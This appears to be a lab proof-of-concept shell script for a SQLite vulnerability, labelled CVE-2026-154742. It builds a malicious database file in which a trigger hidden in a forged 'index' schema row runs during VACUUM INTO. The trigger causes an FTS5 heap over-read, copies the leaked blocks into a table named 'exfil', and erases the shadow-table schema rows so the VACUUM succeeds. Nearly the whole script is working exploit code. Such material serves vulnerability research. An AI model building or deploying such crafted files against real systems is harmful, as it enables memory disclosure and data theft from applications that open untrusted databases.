#!/bin/sh
# Build trig154742.db: CVE-2026-154742 (FTS5 secure-delete over-read in
# fts5FlushOneHash) reached through VACUUM main INTO + a trigger smuggled in a
# type='index' sqlite_schema row (same trick as agents/dml-triggers/poc/build_trig1.sh).
# Lab only (no device).  Needs a 3.53.0 CLI with DBPAGE: sqlite3_353_pg.
#
# Trigger body (runs in vacuum_db while VACUUM copies table src):
#   1. secure-delete=1 ; insert rows 3 ('aa') and 4 ('zz')
#   2. the forum PoC statement (delete rowid 3 + reinsert it with a long text while
#      the fts5vocab scan advances from 'a0' to 'aa')
#   3. 'flush'  -> fts5FlushOneHash reads 130 bytes past the 136-byte hash entry
#   4. INSERT INTO exfil SELECT id, block FROM v_data  (exfil is a real table of main)
#   5. DELETE FROM sqlite_schema WHERE name IN (shadow tables): removes the FTS5
#      shadow-table rows from vacuum_db's schema so that the VACUUM copy step
#      (INSERT INTO vacuum_db.T SELECT * FROM main.T for every vacuum_db table) does
#      not fail on main.v_data; VACUUM then ends rc=0 and out.db is a valid file.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
OUT=${1:-$HERE/trig154742.db}
SQLITE=${SQLITE353_PG:-/tmp/fts5-154742/bin/sqlite3_353_pg}
rm -f "$OUT"
"$SQLITE" "$OUT" >/dev/null <<'SQL'
.dbconfig defensive off
CREATE TABLE a_dr(i INTEGER PRIMARY KEY, lo);
INSERT INTO a_dr VALUES(1,'zz'),(2,'a');
CREATE TABLE exfil(id INTEGER, block BLOB);
CREATE TABLE src(x);
INSERT INTO src VALUES(1);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'CREATE VIRTUAL TABLE v USING fts5(body, content='''')');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vvcreate','vv',0,'CREATE VIRTUAL TABLE vv USING fts5vocab(v, instance)');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','src',0,'CREATE TRIGGER tr AFTER INSERT ON src BEGIN INSERT INTO v(v, rank) VALUES(''secure-delete'', 1); INSERT INTO v(rowid, body) VALUES(3,''aa''),(4,''zz''); INSERT INTO v(rowid, body, v) SELECT CASE WHEN a_dr.i=1 THEN 2 ELSE 3 END, CASE WHEN a_dr.i=1 THEN ''a0 aa'' WHEN vv.term=''a0'' THEN ''aa'' ELSE ''aa '' || replace(hex(zeroblob(253)),''00'',''x '') || ''aa'' END, CASE WHEN a_dr.i=2 AND vv.term=''a0'' THEN ''delete'' END FROM a_dr CROSS JOIN vv WHERE vv.term>=a_dr.lo LIMIT 3; INSERT INTO v(v) VALUES(''flush''); INSERT INTO exfil SELECT id, block FROM v_data; DELETE FROM sqlite_schema WHERE name IN (''v_data'',''v_idx'',''v_docsize'',''v_config''); END');
PRAGMA writable_schema=RESET;
SQL
ls -l "$OUT"
sha256sum "$OUT"
